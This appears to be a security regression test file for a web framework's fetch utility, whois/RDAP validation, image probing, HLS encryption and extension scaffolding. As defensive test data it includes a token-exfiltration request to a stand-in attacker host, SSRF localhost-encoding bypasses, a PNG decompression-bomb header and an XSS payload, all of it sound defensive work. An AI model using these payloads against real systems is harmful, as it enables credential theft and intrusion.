import { describe, expect, it } from 'bun:test'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { createProtectedAudioPlaylist } from '../../audio/src/index'
import { scaffoldExtensionProject } from '../../browser-extension/src/scaffold'
import { wrapForWebKit } from '../../browser-extension/src/webkit-scripts'
import { probeImageHeaderDimensions } from '../../image/src/index'
import { createProtectedVideoPlaylist } from '../../video/src/index'
import { rdapLookup, validateWhoisTarget } from '../src/index'

describe('Wave 2 Browser, Whois, Media & Extension Hardening (#134–#137, #140, #151–#158)', () => {
  it('#134: browser fetch blocks protocol-relative token exfiltration and tolerates malformed cookies', async () => {
    const { Fetch } = await import('../../browser/src/utils/fetch')
    const capturedHeaders: Headers[] = []
    const origFetch = globalThis.fetch
    const origWindow = (globalThis as any).window
    const origDoc = (globalThis as any).document
    try {
      ;(globalThis as any).window = { location: { origin: 'https://app.example.com' } }
      ;(globalThis as any).document = { cookie: 'XSRF-TOKEN=%E0%A4%A; other=1' }
      Fetch.setToken('super-secret-jwt')
      Fetch.baseURL = 'https://app.example.com'
      globalThis.fetch = (async (_input: any, init?: RequestInit) => {
        capturedHeaders.push(new Headers(init?.headers))
        return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'content-type': 'application/json' } })
      }) as any

      // Protocol-relative cross-origin URL must NOT receive Bearer or CSRF headers
      await Fetch.post('//evil.attacker.test/steal', { a: 1 })
      expect(capturedHeaders[0]!.get('Authorization')).toBeNull()
      expect(capturedHeaders[0]!.get('X-XSRF-TOKEN')).toBeNull()

      // Same-origin request DOES receive Bearer and malformed cookie doesn't throw URIError
      await Fetch.post('/api/profile', { a: 1 })
      expect(capturedHeaders[1]!.get('Authorization')).toBe('Bearer super-secret-jwt')
    }
    finally {
      Fetch.setToken('')
      globalThis.fetch = origFetch
      ;(globalThis as any).window = origWindow
      ;(globalThis as any).document = origDoc
    }
  })

  it('#135: validateWhoisTarget & rdapLookup reject shorthand IPv4, single-label hosts, and private IPv6 forms', async () => {
    expect(() => validateWhoisTarget('127.1', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('2130706433', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('0x7f000001', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('0177.0.0.1', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('redis', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('[64:ff9b::127.0.0.1]', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('[::ffff:0:127.0.0.1]', 43)).toThrow(/Disallowed private/)
    expect(() => validateWhoisTarget('whois.verisign-grs.com', 43)).not.toThrow()

    await expect(rdapLookup('example.com', { endpoint: 'https://127.1/domain/' })).rejects.toThrow(/Disallowed private/)
  })

  it('#136: probeImageHeaderDimensions detects decompression bomb dimensions before decoding', () => {
    // Minimal 24-byte PNG header claiming 50000 x 50000 pixels (2.5 billion pixels)
    const bombPng = new Uint8Array(24)
    bombPng.set([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A], 0)
    const view = new DataView(bombPng.buffer)
    view.setUint32(16, 50_000, false)
    view.setUint32(20, 50_000, false)
    const dims = probeImageHeaderDimensions(bombPng)
    expect(dims).toEqual({ width: 50_000, height: 50_000 })
    expect(dims!.width * dims!.height).toBeGreaterThan(100_000_000)
  })

  it('#153: audio & video HLS encryption reuse a single imported CryptoKey across multiple segments', async () => {
    const key = new Uint8Array(16).fill(7)
    const segments = [
      { uri: 'seg0.ts', duration: 4, data: new Uint8Array([1, 2, 3, 4]) },
      { uri: 'seg1.ts', duration: 4, data: new Uint8Array([5, 6, 7, 8]) },
    ]
    const audioOut = await createProtectedAudioPlaylist(segments, { key, keyUri: 'https://cdn.example.com/k' })
    expect(audioOut.encrypted).toBe(true)
    expect(Object.keys(audioOut.files)).toEqual(['seg0.ts', 'seg1.ts'])

    const videoOut = await createProtectedVideoPlaylist(segments, { key, keyUri: 'https://cdn.example.com/k' })
    expect(videoOut.encrypted).toBe(true)
    expect(Object.keys(videoOut.files)).toEqual(['seg0.ts', 'seg1.ts'])
  })

  it('#155 & #157: extension scaffold escapes HTML/TS strings and WebKit runtime.onMessage does not prematurely resolve undefined', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'stacks-w2-ext-'))
    try {
      await scaffoldExtensionProject({
        cwd: dir,
        name: '<img src=x onerror=alert(1)>',
        target: 'chrome',
      })
      const popupHtml = readFileSync(join(dir, 'resources/views/popup.stx'), 'utf8')
      expect(popupHtml).not.toContain('<img')
      expect(popupHtml).toContain('&lt;img')
    }
    finally {
      rmSync(dir, { recursive: true, force: true })
    }

    const wrapped = wrapForWebKit('chrome.runtime.onMessage.addListener(() => true)', { handler: 'testBridge', world: 'isolated' })
    expect(wrapped.source).toContain('settleOne')
    expect(wrapped.source).toContain('30000')
  })
})
